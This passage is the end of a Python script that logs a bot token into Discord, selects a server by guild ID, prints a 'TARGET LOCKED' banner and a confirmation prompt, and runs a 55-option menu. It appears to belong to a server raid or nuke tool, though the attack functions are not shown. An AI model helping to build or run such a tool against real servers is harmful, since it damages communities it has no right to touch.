            log(f"Authenticated: {bot['username']}#{bot.get('discriminator','0')}", G)
            break
        err(f"Invalid token (HTTP {st}) — try again")

    guild = {}
    while True:
        GUILD_ID = _input_required("Server (Guild) ID: ")
        sess = await _make_sess()
        async with sess:
            st, guild = await aget(sess, f"/guilds/{GUILD_ID}?with_counts=true")
        if st == 200:
            log(f"Target: {guild['name']} | {guild.get('approximate_member_count','?')} members", G)
            break
        err(f"Server not found or bot is not in it (HTTP {st}) — try again")

    print(f"\n{R}{B}{'█'*55}")
    print(f"  TARGET LOCKED: {guild['name']}")
    print(f"  MEMBERS: {guild.get('approximate_member_count','?')}")
    print(f"{'█'*55}{RS}")
    confirm = _input_required("Type PROCEED to continue: ")
    if confirm != "PROCEED":
        print(f"{R}Aborted{RS}"); sys.exit(0)

def main():
    run(_login())
    while True:
        print_menu()
        try:
            choice = input(f"{Y}Select (0-55): {RS}").strip()
        except (KeyboardInterrupt, EOFError):
            print(f"\n{R}Exiting...{RS}"); break

        if choice == "0":
            print(f"{R}Goodbye.{RS}"); break

        try:
            num = int(choice)
            fn  = next((f for n, _, f in MENU if n == num), None)
            if fn:
                print(f"\n{Y}{'─'*55}{RS}")
                try:
                    fn()
                except KeyboardInterrupt:
                    warn("Cancelled by user")
                except Exception as e:
                    err(f"Error: {e}")
                input(f"\n{DIM}  Press Enter to continue...{RS}")
            else:
                err(f"Invalid option (1–55 or 0 to exit)")
        except ValueError:
            err("Enter a number")

if __name__ == "__main__":
    main()